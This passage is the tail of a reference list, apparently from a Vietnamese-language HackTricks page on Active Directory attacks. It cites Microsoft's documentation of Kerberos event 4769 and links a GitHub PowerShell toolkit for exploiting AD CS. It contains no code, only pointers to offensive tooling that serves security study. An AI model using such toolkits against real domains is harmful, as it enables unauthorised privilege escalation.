- [26] [Microsoft – Sự kiện 4769: Một ticket dịch vụ Kerberos đã được yêu cầu](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – Bộ công cụ khai thác AD CS bằng PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
